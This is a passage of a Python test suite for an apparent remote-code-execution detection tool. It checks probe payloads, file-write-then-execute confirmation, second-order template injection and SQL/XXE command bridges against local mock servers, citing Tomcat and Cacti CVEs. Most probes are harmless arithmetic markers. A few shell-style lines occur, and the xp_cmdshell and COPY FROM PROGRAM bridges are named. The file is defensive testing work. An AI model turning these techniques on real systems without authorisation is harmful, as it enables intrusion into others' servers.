        record = make_record(environment="windows", context="powershell")
        with local_target(route) as base:
            results = self.gen.run_detection(
                [record], url=f"{base}/lookup?host=FUZZ", methods=["reflected"])
        confirmed = [r for r in results if r["verdict"] == "executed"]
        self.assertTrue(confirmed, results)
        self.assertEqual(rcekit.overall_detection_verdict(results), "executed")

        # And the same target, told the sink is POSIX: the probes are then
        # written in a dialect this sink does not evaluate, so nothing confirms.
        unix_record = make_record(environment="unix", context="raw")
        with local_target(route) as base:
            unix_results = self.gen.run_detection(
                [unix_record], url=f"{base}/lookup?host=FUZZ", methods=["reflected"],
                config={"sink_env": "unix"})
        self.assertFalse([r for r in unix_results if r["verdict"] == "executed"],
                         "a POSIX probe must not confirm on a sink that only "
                         "evaluates PowerShell")

    def test_a_dialect_with_no_shape_for_a_rung_tests_nothing_and_says_so(self):
        """The recurring defect class, restated for the dialect split.

        `--sink-env windows --sink-shape subshell` names a rung cmd.exe has no
        syntax for, so there is nothing to send. The run must report
        `nothing-tested`, not `negative`: a run that tested nothing reading as
        "not vulnerable" is the failure mode that most damages the tool."""
        def route(method, path, params, headers, body):
            return 200, "PING %s" % params.get("host", "")

        record = make_record(environment="windows", context="raw")
        config = {"sink_env": "windows", "sink_shapes": ("subshell",)}
        with local_target(route) as base:
            results = self.gen.run_detection(
                [record], url=f"{base}/lookup?host=FUZZ",
                methods=["reflected", "time"], config=config)
        self.assertEqual([r["verdict"] for r in results], [])
        self.assertEqual(rcekit.overall_detection_verdict(results), "nothing-tested")


class WriteThenExecuteTestCase(unittest.TestCase):
    """The `write` method: a write primitive proven to be RCE by executing it.

    The inverse of `file`. Nothing in the vulnerable response is computed — the
    request stores a file — so `reflected` and `eval` correctly report
    `negative` on a target that is fully exploitable. The three tiers this
    method separates are the whole point, and merging any two of them would be
    a lie in one direction or the other."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")
        self.read_url = "/uploads/rcekit-probe.jsp"

    def _method(self, **config):
        config.setdefault("write_read_url", "https://target.example/uploads/probe.jsp")
        return rcekit.WriteThenExecute(self.gen, config)

    def _probes(self, method=None, record=None, seed=4):
        import random as _random
        return (method or self._method()).build_probes(
            record or self.rec, _random.Random(seed))

    def test_the_product_fits_a_signed_32_bit_int(self):
        """The interpreter on the other side is usually not Python.

        JSP and ASPX are 3 of the 5 languages this method writes, and both
        evaluate `a*b` as a 32-bit signed int. RCEKit computes the same
        expression in Python, where it does not overflow, so a product past
        2**31-1 makes the two disagree and the run reports `negative` against a
        target that is fully exploitable.

        Measured against Tomcat 8.5.19 (CVE-2017-12615), writing the probe by
        PUT and fetching it back: `97233*38786` came back `-523688158` where
        RCEKit expected `3771279138`, and `4721*8093` came back `38207053`,
        matching exactly. With the old range, 56% of runs drew a pair that
        overflows -- and the operands are drawn once per run, so there is no
        second probe to save it.

        Many seeds, because one is a sample of a range and the claim is about
        the range."""
        ceiling = 2 ** 31 - 1
        import random as _random
        for seed in range(400):
            method = self._method(write_langs=["jsp"])
            method.build_probes(self.rec, _random.Random(seed))
            a, b, _t1, _t2 = method._operands
            with self.subTest(seed=seed):
                self.assertLessEqual(
                    a * b, ceiling,
                    f"seed {seed}: {a}*{b} = {a * b} overflows a signed 32-bit "
                    f"int, so a JSP or ASPX target computes something else")

    def test_a_target_whose_ints_are_32_bit_still_confirms(self):
        """The same claim from the outside: a store that interprets the file the
        way a JVM does confirms rather than coming back negative.

        The route is the one that failed on Tomcat -- write the probe, fetch it
        back, read the product -- with the evaluator wrapping to 32 bits the way
        `<%= %>` does. Nothing here is about the delimiters; it is about the
        width of the integer behind them."""
        def route(method, path, params, headers, body):
            if path == self.read_url:
                content = store.get("file")
                if content is None:
                    return 404, "Not Found"

                def wrap(match):
                    product = int(match.group(1)) * int(match.group(2))
                    # Two's-complement wrap into a signed 32-bit int, which is
                    # what a JVM does and what Python does not.
                    return str((product + 2 ** 31) % 2 ** 32 - 2 ** 31)

                return 200, re.sub(r"<%=\s*(\d+)\*(\d+)\s*%>", wrap, content)
            store["file"] = params.get("content", "")
            return 200, "stored"

        store = {}
        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/upload?content=FUZZ", methods=["write"],
                config={"write_read_url": base + self.read_url})
        self.assertEqual(
            rcekit.overall_detection_verdict(results), "executed",
            "a target whose ints are 32 bits did not confirm: "
            + "; ".join(r.get("detail", "") for r in results))

    def test_the_written_probe_carries_no_whitespace(self):
        """A sink that splits its input on whitespace gets a broken file.

        Measured against the sink this was written for: RRDtool 1.7.2, reached
        through Cacti's `right_axis_label` (CVE-2025-24367), writes the file
        from a `LINE1:out:<content>` argument. Fed
        `RKAAA<?=7*6?>RKBBB` it produced a 47-byte file with the content
        intact; fed `RKAAA<?= 7*6 ?>RKBBB` it produced no file at all and
        answered `ERROR: '7*6' is not a valid function name in 7*6`. The
        whitespace was the whole difference.

        Whitespace inside `<?= ?>` and `<%= %>` is optional, so dropping it
        costs nothing and buys every sink that tokenises on spaces. The probe is
        asserted whole rather than the templates alone, because the tags and the
        expression are substituted in and any one of them could reintroduce a
        space."""
        for lang in sorted(rcekit.WriteThenExecute.LANGUAGES):
            if lang == "jspx":
                # XML, and its root element carries namespace attributes that
                # cannot lose their spaces. A sink that tokenises on whitespace
                # was never going to carry a jspx document anyway.
                continue
            with self.subTest(language=lang):
                probes = self._probes(self._method(write_langs=[lang]))
                self.assertTrue(probes, f"{lang} built no probe")
                for probe in probes:
                    self.assertNotRegex(
                        probe.payload, r"\s",
                        f"{lang} probe carries whitespace: {probe.payload!r}")

    def test_the_language_templates_declare_no_whitespace(self):
        """The same claim one level down, so a new language cannot arrive with a
        space in it and be caught only by whichever sink it silently fails
        against."""
        for lang, spec in rcekit.WriteThenExecute.LANGUAGES.items():
            if lang == "jspx":
                continue
            with self.subTest(language=lang):
                self.assertNotRegex(
                    spec["template"], r"\s",
                    f"{lang} template carries whitespace: {spec['template']!r}")

    def _store_target(self, mode):
        """A target with a write primitive, in one of three postures.

        `exec` interprets the stored file, `verbatim` serves it as text, and
        `nowrite` stores nothing at all — the three outcomes the method has to
        tell apart."""
        store = {}

        def route(method, path, params, headers, body):
            if path == self.read_url:
                content = store.get("file")
                if content is None:
                    return 404, "Not Found"
                if mode == "exec":
                    return 200, re.sub(r"<%=\s*(\d+)\*(\d+)\s*%>",
                                       lambda m: str(int(m.group(1)) * int(m.group(2))),
                                       content)
                return 200, content
            if mode != "nowrite":
                store["file"] = params.get("content", "")
            return 200, "stored"

        return route

    # -- probe shape ---------------------------------------------------------

    def test_the_probe_is_a_file_body_not_a_shell_command(self):
        for probe in self._probes():
            self.assertNotIn(";", probe.payload.split("<")[0])
            self.assertFalse(probe.payload.startswith(("; ", "| ", "&& ")))

    def test_the_product_is_computed_locally_from_random_operands(self):
        low = rcekit.WriteThenExecute.OPERAND_LOW
        high = rcekit.WriteThenExecute.OPERAND_HIGH
        for probe in self._probes():
            operands = re.search(r"(\d+)\*(\d+)", probe.payload)
            self.assertIsNotNone(operands, probe.payload)
            a, b = int(operands.group(1)), int(operands.group(2))
            # Read off the declared range rather than a hard-coded digit count,
            # which pinned the width and not the behaviour -- and assert the
            # range, which the width only implied, so operands cannot drift out
            # of it unnoticed.
            for operand in (a, b):
                self.assertTrue(low <= operand <= high,
                                f"{operand} is outside the declared operand "
                                f"range {low}-{high}")
            product = a * b
            self.assertIn(str(product), probe.expected)
            # Reflection returns the one-liner, never the product.
            self.assertNotIn(str(product), probe.payload)

    def test_operands_are_drawn_once_per_run_not_once_per_carrier(self):
        """One write, not one per carrier.

        Carriers reduce to (environment, context) pairs and there are a dozen
        of them with the raw context alone. Fresh operands per carrier would be
        random in the same sense and would also write the file a dozen times —
        for a state-changing method that is not a cost, it is a blast radius."""
        method = self._method()
        first = [p.payload for p in self._probes(method)]
        second = [p.payload for p in self._probes(
            method, make_record(environment="php", context="raw"))]
        self.assertEqual(first, second)
        # A fresh run does draw new operands: the instance is what pins them,
        # not the method.
        self.assertNotEqual(
            first, [p.payload for p in self._probes(self._method(), seed=9)])

    def test_languages_sharing_a_template_share_a_probe(self):
        method = self._method(write_read_url="https://target.example/download?id=7")
        carriers = [p.carrier for p in self._probes(method)]
        # Which interpreter ran identical bytes is not something the response
        # can distinguish, so the finding names all of them rather than guessing.
        self.assertIn("jsp/aspx/erb", carriers)
        self.assertEqual(len(carriers), 3, carriers)

    def test_auto_infers_the_language_from_the_read_back_url(self):
        cases = [("https://t/x/probe.jsp", ["jsp"]), ("https://t/a.phtml", ["php"]),
                 ("https://t/a.jspx", ["jspx"]), ("https://t/a.aspx", ["aspx"])]
        for url, expected in cases:
            with self.subTest(url=url):
                self.assertEqual(self._method(write_read_url=url)._selected_languages(),
                                 expected)

    def test_an_extension_it_cannot_read_writes_every_language(self):
        # Guessing would be worse than paying for three requests.
        method = self._method(write_read_url="https://t/download?file=probe.jsp")
        self.assertEqual(len(method._selected_languages()), len(method.LANGUAGES))

    def test_parse_write_langs_refuses_a_typo(self):
        self.assertIsNone(rcekit.parse_write_langs(None))
        self.assertIsNone(rcekit.parse_write_langs("auto"))
        self.assertEqual(rcekit.parse_write_langs("jsp, php"), ("jsp", "php"))
        with self.assertRaises(ValueError) as caught:
            rcekit.parse_write_langs("jsp,jsp2")
        self.assertIn("jsp2", str(caught.exception))

    # -- applicability -------------------------------------------------------

    def test_it_needs_the_read_back_url(self):
        self.assertFalse(rcekit.WriteThenExecute(self.gen, {}).applicable(self.rec))
        self.assertEqual(
            self._probes(rcekit.WriteThenExecute(self.gen, {})), [])

    def test_it_declines_the_break_out_contexts_and_keeps_the_transport_ones(self):
        # The payload is the whole file, so there is no surrounding command or
        # query to break out of; wrapping it in "'; ... -- " writes a broken
        # file. A transport context is the opposite case — the payload has to
        # survive that serialization to land intact.
        method = self._method()
        for context in ("sql", "javascript", "php", "shell_single_quoted", "attribute"):
            with self.subTest(context=context):
                self.assertFalse(method.applicable(make_record(context=context)))
        for context in ("raw", "json", "xml", "yaml"):
            with self.subTest(context=context):
                self.assertTrue(method.applicable(make_record(context=context)))

    def test_a_json_body_still_lands_intact(self):
        method = self._method(write_read_url="https://t/a.jspx")
        probe = self._probes(method, make_record(context="json"))[0]
        self.assertIn(chr(92) + '"', probe.payload)
        # The fetched file carries the decoded content, so that is what the
        # verbatim check must look for.
        self.assertNotIn(chr(92) + '"', probe.forbidden)

    # -- the three tiers -----------------------------------------------------

    def test_an_interpreted_upload_directory_is_confirmed(self):
        with local_target(self._store_target("exec")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/upload?content=FUZZ", methods=["write"],
                config={"write_read_url": base + self.read_url})
        self.assertEqual(rcekit.overall_detection_verdict(results), "executed")
        confirmed = [r for r in results if r["verdict"] == "executed"]
        self.assertTrue(confirmed)
        self.assertIn("EXECUTED", confirmed[0]["detail"])
        self.assertIn("remove the file", confirmed[0]["cleanup"])

    def test_a_served_but_uninterpreted_directory_is_needs_review(self):
        """The distinction the method exists for.

        An upload directory that is served but not interpreted is a real
        finding and is not remote code execution. Calling it `executed` would
        break the guarantee the whole tool rests on; calling it `negative`
        would throw away an arbitrary file write.

        It is `file-write` and not `needs-review`: the file is on the target and
        RCEKit read it back, so there is nothing here under review. Until 3.0.0
        this reported `needs-review` while its own evidence line opened with the
        word "executed"."""
        with local_target(self._store_target("verbatim")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/upload?content=FUZZ", methods=["write"],
                config={"write_read_url": base + self.read_url})
        self.assertEqual(rcekit.overall_detection_verdict(results), "file-write")
        self.assertFalse([r for r in results if r["verdict"] == rcekit.EXECUTION_TIER])
        self.assertFalse([r for r in results if r["verdict"] == "needs-review"],
                         "a write RCEKit read back is not a candidate")
        written = [r for r in results if r["verdict"] == "file-write"]
        self.assertTrue(written)
        self.assertIn("ARBITRARY FILE WRITE", written[0]["detail"])
        # And the evidence no longer contradicts its own status. The string used
        # to open "ARBITRARY FILE WRITE confirmed" under a `needs-review`
        # verdict -- the tool's own prose disagreeing with the tool's own tier.
        # Pinned on the exact opening, because the words "not executed" appear
        # later in the same sentence and legitimately so.
        self.assertTrue(written[0]["detail"].startswith("ARBITRARY FILE WRITE --"),
                        written[0]["detail"])
        # The artifact is on the target either way, so the cleanup line rides
        # with this tier too.
        self.assertIn("remove the file", written[0]["cleanup"])

    def test_the_verbatim_finding_prints_its_cleanup_line_through_the_cli(self):
        """The regression that moving this tier could have introduced.

        A `cleanup` key in the result dict is not the operator seeing it. The
        line was printed in two places in the whole report -- the execution
        section, and the NEEDS-REVIEW block this verdict used to share with
        `time`, `boolean` and `deser`'s fingerprint. Moving it to its own tier
        moved it out of the only block that printed it, and the file is on the
        target: an unmentioned artifact is the thing the cleanup line exists to
        prevent. Driven through the real CLI, because that is where the gap
        would have been."""
        with local_target(self._store_target("verbatim")) as base:
            result = subprocess.run(
                [sys.executable, str(SCRIPT), "--acknowledge-consent",
                 "--verify-url", f"{base}/upload?content=FUZZ",
                 "--methods", "write", "--verify-active-risk", "stateful",
                 "--write-url-template", base + self.read_url,
                 "--environments", "unix", "--contexts", "raw"],
                capture_output=True, text=True, timeout=300)
        self.assertIn("ARBITRARY FILE WRITE", result.stdout, result.stdout[-2000:])
        self.assertIn("cleanup:", result.stdout, result.stdout[-2000:])
        self.assertNotIn("NEEDS-REVIEW", result.stdout)

    def test_a_target_that_stores_nothing_is_negative(self):
        with local_target(self._store_target("nowrite")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/upload?content=FUZZ", methods=["write"],
                config={"write_read_url": base + self.read_url})
        self.assertEqual(rcekit.overall_detection_verdict(results), "negative")
        self.assertTrue(results)

    def test_a_read_back_url_that_never_answers_is_an_error_not_a_negative(self):
        # A delivery failure on the confirmation channel says nothing about the
        # target, and reporting it as `negative` would be the same defect this
        # project keeps finding under a new name.
        with local_target(self._store_target("exec")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/upload?content=FUZZ", methods=["write"],
                config={"write_read_url": "http://127.0.0.1:1/nothing-here.jsp"})
        self.assertEqual(rcekit.overall_detection_verdict(results), "error")
        self.assertTrue(all(r["verdict"] == "error" for r in results), results)

    def test_a_control_that_already_carries_the_value_is_inconclusive(self):
        # The differential still governs: a computed value present without the
        # payload is not attributable to execution.
        method = self._method()
        probe = self._probes(method)[0]
        obs = Observation(status=200, body="", control_body=probe.expected,
                          followup_body=probe.expected)
        self.assertEqual(method.confirm(obs, probe).status, "inconclusive")

    def test_the_write_method_does_not_ride_the_sink_shape_ladder(self):
        # Its probes are file content, not shell, so no separator or quote
        # break-out applies — the same reason `eval` is absent.
        self.assertNotIn("write", rcekit.SHELL_PROBE_METHODS)
        self.assertNotIn("write", rcekit.CHEAP_DETECTION_METHODS)
        self.assertIn("write", rcekit.STATE_CHANGING_METHODS)


class ObservedChannelTestCase(unittest.TestCase):
    """Second-order execution: the probe lands on one request and runs on another.

    Stored SSTI rendered on a profile page, a payload written to a log a
    template engine later renders, a queued job. The engine diffs the response
    it injected into, so every one of these read `negative` however exploitable
    the target was.

    It stays fully differential — which is why it can legitimately reach
    `executed` — and the rule that keeps it so is that a probe's value is
    looked for on the observed channel **only when the payload does not already
    carry it**. Without that rule, `file` and `oob` (whose expected value is a
    token sitting verbatim in the payload) would confirm on any target that
    merely stores the payload and renders it back."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    @staticmethod
    def _render_ssti(text):
        return re.sub(r"\{\{\s*(\d+)\*(\d+)\s*\}\}",
                      lambda m: str(int(m.group(1)) * int(m.group(2))), text)

    def _stored_route(self, render, store="overwrite", seed=""):
        """A target that stores on one path and shows it on another.

        `overwrite` is the shape the acceptance case uses (a profile field);
        `append` is the log/comment-list shape. They exercise different halves
        of the machinery, so both are modelled."""
        held = {"value": seed}

        def route(method, path, params, headers, body):
            if path == "/profile":
                return 200, "<h1>bio</h1>" + render(held["value"])
            if store == "append":
                held["value"] += "\n" + params.get("bio", "")
            else:
                held["value"] = params.get("bio", "")
            return 200, "saved"

        return route

    # -- the eligibility rule ------------------------------------------------

    def test_only_a_value_absent_from_its_own_payload_is_observable(self):
        observable = {"expected": "RKA123RKB", "payload": "RKA$((1+2))RKB"}
        reflected_token = {"expected": "RKTOKEN", "payload": "echo RKTOKEN > /tmp/x"}
        self.assertTrue(RCEKit._observable(observable))
        self.assertFalse(RCEKit._observable(reflected_token))
        self.assertFalse(RCEKit._observable({"expected": "", "payload": "sleep 2"}))

    def test_a_store_and_echo_target_confirms_nothing(self):
        """The false-positive vector, driven end to end.

        The app stores the payload and renders it verbatim — no evaluation
        anywhere. Every probe's payload comes back on the observed page, so a
        naive implementation would confirm all of them."""
        with local_target(self._stored_route(lambda text: text)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"],
                max_payloads=12,
                config={"observe_url": f"{base}/profile", "observe_poll": 0.2,
                        "observe_timeout": 0.5})
        self.assertFalse([r for r in results if r["verdict"] == "executed"],
                         "a target that only echoes the payload must not confirm")
        self.assertEqual({r["observe_status"] for r in results}, {"polled"})

    # -- the two channel shapes ----------------------------------------------

    def test_stored_ssti_on_an_overwriting_field_confirms(self):
        """The acceptance case: inject on POST, execution renders on GET.

        The store *overwrites*, so every probe but the last is gone by the time
        a post-batch poll would run — the observed channel has to be read
        between probes or this oracle confirms nothing on the shape it exists
        for."""
        with local_target(self._stored_route(self._render_ssti)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"],
                max_payloads=12,
                config={"observe_url": f"{base}/profile", "observe_poll": 0.2,
                        "observe_timeout": 1.0})
        confirmed = [r for r in results if r["verdict"] == "executed"]
        self.assertTrue(confirmed, results)
        self.assertEqual(rcekit.overall_detection_verdict(results), "executed")
        self.assertIn("OBSERVED channel", confirmed[0]["detail"])
        self.assertEqual(confirmed[0]["observe_status"], "executed")

    def test_an_appending_channel_confirms_after_the_batch(self):
        with local_target(self._stored_route(self._render_ssti, store="append")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"],
                max_payloads=12,
                config={"observe_url": f"{base}/profile", "observe_poll": 0.2,
                        "observe_timeout": 1.0})
        self.assertEqual(rcekit.overall_detection_verdict(results), "executed")

    # -- the differential ----------------------------------------------------

    def test_a_value_already_in_the_pre_injection_control_does_not_confirm(self):
        """The control is taken before any probe, and it has to be.

        The premise is that a probe changes what the endpoint renders, so a
        control taken afterwards would already contain what it is meant to rule
        out."""
        method = rcekit.ReflectedMath(self.gen, {})
        result = {"verdict": "negative", "expected": "RKA999RKB",
                  "payload": "RKA$((1+2))RKB", "detail": ""}
        control = [("response body", "nightly report: RKA999RKB")]
        upgraded = self.gen._observe_match(
            result, [("response body", "RKA999RKB")], control, "http://t/o")
        self.assertFalse(upgraded)
        self.assertEqual(result["verdict"], "negative")
        self.assertEqual(result["observe_status"], "in-control")
        del method

    def test_one_probes_leftover_value_cannot_confirm_another(self):
        # Each probe carries its own operands, so a value an earlier probe left
        # on a shared channel does not match a later probe's expectation.
        first = {"verdict": "negative", "expected": "RKA111RKB",
                 "payload": "RKA$((1+2))RKB", "detail": ""}
        second = {"verdict": "negative", "expected": "RKC222RKD",
                  "payload": "RKC$((3+4))RKD", "detail": ""}
        channels = [("response body", "RKA111RKB")]
        self.assertTrue(self.gen._observe_match(first, channels, [], "http://t/o"))
        self.assertFalse(self.gen._observe_match(second, channels, [], "http://t/o"))

    # -- it is additive ------------------------------------------------------

    def test_a_run_without_the_flag_is_unchanged(self):
        with local_target(self._stored_route(self._render_ssti)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"])
        self.assertTrue(results)
        # No observe bookkeeping at all, and no second-order confirmation: the
        # in-band response says "saved" and nothing else.
        self.assertFalse([r for r in results if "observe_status" in r])
        self.assertFalse([r for r in results if r["verdict"] == "executed"])

    def test_an_in_band_confirmation_is_never_downgraded(self):
        # Only a non-confirmed verdict can be upgraded, so observing can add
        # findings and never remove one.
        def route(method, path, params, headers, body):
            if path == "/observe":
                return 200, "nothing here"
            return 200, "PING " + self._render_ssti(params.get("q", ""))

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/search?q=FUZZ", methods=["eval"],
                max_payloads=12,
                config={"observe_url": f"{base}/observe", "observe_poll": 0.2,
                        "observe_timeout": 0.5})
        confirmed = [r for r in results if r["verdict"] == "executed"]
        self.assertTrue(confirmed)
        for result in confirmed:
            self.assertNotIn("OBSERVED", result["detail"])

    # -- failure modes -------------------------------------------------------

    def test_an_unreachable_observed_endpoint_is_reported_as_such(self):
        """A run that never read the channel is not a second-order negative.

        The same failure this project keeps finding: the operator asked for an
        oracle, it never ran, and the verdicts below were decided without it."""
        with local_target(self._stored_route(self._render_ssti)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"],
                max_payloads=6,
                config={"observe_url": "http://127.0.0.1:1/gone", "observe_poll": 0.2,
                        "observe_timeout": 0})
        self.assertTrue(results)
        self.assertEqual({r["observe_status"] for r in results}, {"unreachable"})

    def test_an_observed_endpoint_behind_a_login_is_told_apart_from_a_dead_one(self):
        """401/403 on every read is not `polled`, and not `unreachable` either.

        The observed fetch carries no credentials of its own -- deliberately,
        and the README lists that under the engagement controls -- so a page
        behind a login answers this way until the operator hands it a request
        with the session. Reported as its own state so the run can name the
        flag that fixes it instead of letting the negatives below pass for
        second-order ones."""
        def route(method, path, params, headers, body):
            if path == "/profile":
                return 403, "<html><body>Please sign in</body></html>"
            return 200, "<html><body>saved</body></html>"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"],
                max_payloads=6,
                config={"observe_url": f"{base}/profile", "observe_poll": 0.2,
                        "observe_timeout": 0})
        self.assertTrue(results)
        self.assertEqual({r["observe_status"] for r in results}, {"unauthorised"},
                         "a refused read was reported as though the channel had been "
                         "read and carried nothing")

    def test_a_read_that_succeeded_keeps_its_reading_when_a_later_one_is_refused(self):
        """`polled` is a measurement: the channel was read for that probe and
        did not carry the value. The 401/403 state is drawn from the poll phase
        alone, so a session that expires mid-run refuses only the later reads --
        and overwriting `polled` from that claims no read ever succeeded when
        one had."""
        state = {"reads": 0}

        def route(method, path, params, headers, body):
            if path == "/profile":
                state["reads"] += 1
                if state["reads"] <= 3:
                    return 200, "<html><body>nothing here yet</body></html>"
                return 403, "<html><body>Please sign in</body></html>"
            return 200, "<html><body>saved</body></html>"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"],
                max_payloads=6,
                config={"observe_url": f"{base}/profile", "observe_poll": 0.2,
                        "observe_timeout": 0})
        self.assertTrue(results)
        statuses = {r["observe_status"] for r in results}
        # Both, and that is the point: the rows whose channel was read keep
        # their reading, and the rows whose read was refused are reported as
        # never read. The old state overwrote the first kind with the second,
        # so this set was `{"unauthorised"}` alone.
        self.assertIn("polled", statuses,
                      "a row that was read was relabelled as never read")
        self.assertIn("unauthorised", statuses,
                      "the rows whose read was refused were not reported")

    def test_a_control_that_never_connected_does_not_hide_a_refusal(self):
        """Reachability and a reading are different questions.

        A control read that times out leaves the endpoint unproven; every later
        read answering 403 proves it reachable and refusing. Counting a refusal
        as neither reported `unreachable` -- "never answered" -- about an
        endpoint that answered every time, and swallowed the notice naming the
        flag that fixes it."""
        import time as _time

        state = {"reads": 0}

        def route(method, path, params, headers, body):
            if path == "/profile":
                state["reads"] += 1
                if state["reads"] == 1:
                    # The control: answers past the client's timeout.
                    _time.sleep(6)
                return 403, "<html><body>Please sign in</body></html>"
            return 200, "<html><body>saved</body></html>"

        with local_target(route) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"],
                max_payloads=6, timeout=2,
                config={"observe_url": f"{base}/profile", "observe_poll": 0.2,
                        "observe_timeout": 0})
        self.assertTrue(results)
        statuses = {r["observe_status"] for r in results}
        self.assertNotIn("unreachable", statuses,
                         "an endpoint that refused every read was reported as one that "
                         "never answered")
        self.assertIn("unauthorised", statuses)

    def test_an_observed_endpoint_that_answers_is_not_called_unauthorised(self):
        with local_target(self._stored_route(self._render_ssti, store="append")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"],
                max_payloads=6,
                config={"observe_url": f"{base}/profile", "observe_timeout": 0})
        self.assertNotIn("unauthorised", {r["observe_status"] for r in results})

    def test_a_zero_timeout_reads_once_and_does_not_wait(self):
        """`--observe-timeout 0` means "read it once", not "use the default".

        It is falsy, so an `or`-style default silently turned a deliberate
        no-wait read into a full minute of polling — measured against a dead
        endpoint, where the run then took 60 seconds to say nothing."""
        import time as _time
        started = _time.time()
        with local_target(self._stored_route(self._render_ssti)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"], max_payloads=4,
                config={"observe_url": "http://127.0.0.1:1/gone", "observe_timeout": 0})
        self.assertLess(_time.time() - started, 20)
        self.assertEqual({r["observe_status"] for r in results}, {"unreachable"})

    def test_one_poll_always_happens_even_at_a_zero_timeout(self):
        with local_target(self._stored_route(self._render_ssti, store="append")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/bio?bio=FUZZ", methods=["eval"],
                max_payloads=6,
                config={"observe_url": f"{base}/profile", "observe_timeout": 0})
        self.assertNotIn("unreachable", {r["observe_status"] for r in results})

    # -- request building ----------------------------------------------------

    def test_observe_request_resolves_both_forms_in_one_place(self):
        self.assertIsNone(rcekit.observe_request({}))
        built = rcekit.observe_request({"observe_url": "https://t/p", "observe_poll": 3})
        self.assertEqual(built["url"], "https://t/p")
        self.assertEqual(built["method"], "GET")
        self.assertEqual(built["poll"], 3)

    def test_a_captured_request_needs_no_injection_marker(self):
        # build_request_inputs requires a marker because its job is to place a
        # payload; the observed endpoint is read, never injected into.
        raw = ("GET /profile/42 HTTP/1.1\r\n"
               "Host: target.example\r\n"
               "Cookie: session=abc\r\n\r\n")
        url, method, data, headers = rcekit.build_plain_request(raw, "https")
        self.assertEqual(url, "https://target.example/profile/42")
        self.assertEqual(method, "GET")
        self.assertIsNone(data)
        self.assertIn("Cookie: session=abc", headers)
        with self.assertRaises(ValueError):
            rcekit.build_plain_request("GET /x HTTP/1.1\r\n\r\n")


class QueryLanguageBridgeTestCase(unittest.TestCase):
    """Bridges: a shell command carried into the OS from inside a query language.

    Several RCEs pass through a query language before reaching the OS —
    Postgres `COPY … FROM PROGRAM`, MSSQL `xp_cmdshell`, XXE `expect://`. The
    design point is that a bridge is a **carrier, not an oracle**: it wraps the
    command the existing methods already build, so `reflected`, `time` and `oob`
    prove execution through it and every tier guarantee is inherited rather than
    re-derived."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="sql")
        self.config = {"bridges": ("auto",), "max_safety": "stateful"}

    _DEFAULT = object()

    def _probes(self, method=ReflectedMath, config=_DEFAULT, record=None):
        import random as _random
        # A sentinel, not `config or self.config`: an empty dict is the "no
        # bridges" case this class has to be able to express, and falsy-or would
        # quietly turn it back into the bridged one.
        if config is self._DEFAULT:
            config = self.config
        return method(self.gen, config).build_probes(
            record or self.rec, _random.Random(3))

    # -- the corpus section --------------------------------------------------

    def test_the_corpus_declares_the_bridges(self):
        self.assertIn("postgres_copy_program", self.gen.bridges)
        for name, bridge in self.gen.bridges.items():
            with self.subTest(bridge=name):
                self.assertIn("__CMD__", bridge["template"],
                              "a bridge carries a command; without the token it carries nothing")
                self.assertIn(bridge.get("sink_env"), rcekit.SINK_ENVIRONMENTS)
                self.assertIn(bridge.get("safety"), rcekit.SAFETY_ORDER)
                self.assertTrue(bridge.get("notes"))

    def test_a_bridge_that_creates_an_object_is_stateful_and_carries_cleanup(self):
        for name, bridge in self.gen.bridges.items():
            with self.subTest(bridge=name):
                if bridge.get("cleanup"):
                    self.assertEqual(bridge["safety"], "stateful", name)
                if bridge.get("safety") == "stateful":
                    self.assertTrue(bridge.get("cleanup"),
                                    "a stateful bridge must say how to undo itself")

    # -- selection -----------------------------------------------------------

    def test_bridges_are_off_by_default(self):
        # A bridge payload is SQL or XML syntax; on an ordinary shell sink it is
        # a request that cannot confirm, so it is never sent unasked.
        payloads = [p.payload for p in self._probes(config={})]
        self.assertTrue(payloads)
        self.assertFalse([p for p in payloads if "COPY" in p or "xp_cmdshell" in p])
        self.assertEqual(rcekit.parse_bridges(None), ())
        self.assertEqual(rcekit.parse_bridges("none"), ())
        self.assertEqual(rcekit.parse_bridges("auto"), ("auto",))
        self.assertEqual(rcekit.parse_bridges("postgres_copy_program"),
                         ("postgres_copy_program",))

    def test_a_bridge_only_gets_a_core_in_its_own_dialect(self):
        # xp_cmdshell hands its argument to cmd.exe, so a POSIX $((a+b)) there
        # is inert text — the same failure the dialect split exists to stop.
        method = ReflectedMath(self.gen, self.config)
        unix = [name for name, _ in method._selected_bridges("unix")]
        windows = [name for name, _ in method._selected_bridges("windows")]
        self.assertIn("postgres_copy_program", unix)
        self.assertNotIn("mssql_xp_cmdshell", unix)
        self.assertIn("mssql_xp_cmdshell", windows)

    def test_a_stateful_bridge_is_held_to_the_safety_ordering(self):
        # Held back by the same flag as every stateful corpus payload, rather
        # than riding in because a detection method built it.
        safe = ReflectedMath(self.gen, {"bridges": ("auto",), "max_safety": "safe"})
        self.assertEqual(safe._selected_bridges("unix"), [])
        intrusive = ReflectedMath(self.gen, {"bridges": ("auto",), "max_safety": "intrusive"})
